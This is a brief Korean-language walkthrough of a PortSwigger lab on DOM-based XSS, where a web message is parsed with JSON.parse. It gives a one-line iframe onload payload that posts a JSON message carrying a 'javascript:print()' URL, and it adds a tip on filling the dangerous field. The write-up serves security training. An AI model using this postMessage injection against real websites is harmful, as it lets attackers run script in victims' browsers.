# 웹 메시지와 JSON.parse를 이용한 DOM XSS

- 원문: [Lab](https://portswigger.net/web-security/dom-based/controlling-the-web-message-source/lab-dom-xss-using-web-messages-and-json-parse)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

web message가 `JSON.parse`되어 처리된다.

## 풀이

JSON 형태로 payload를 보낸다.

```
onload="this.contentWindow.postMessage('{\"type\":\"load-channel\",\"url\":\"javascript:print()\"}','*')"
```

## 포인트

- 메시지 포맷(JSON)에 맞춰 위험 필드를 채운다.
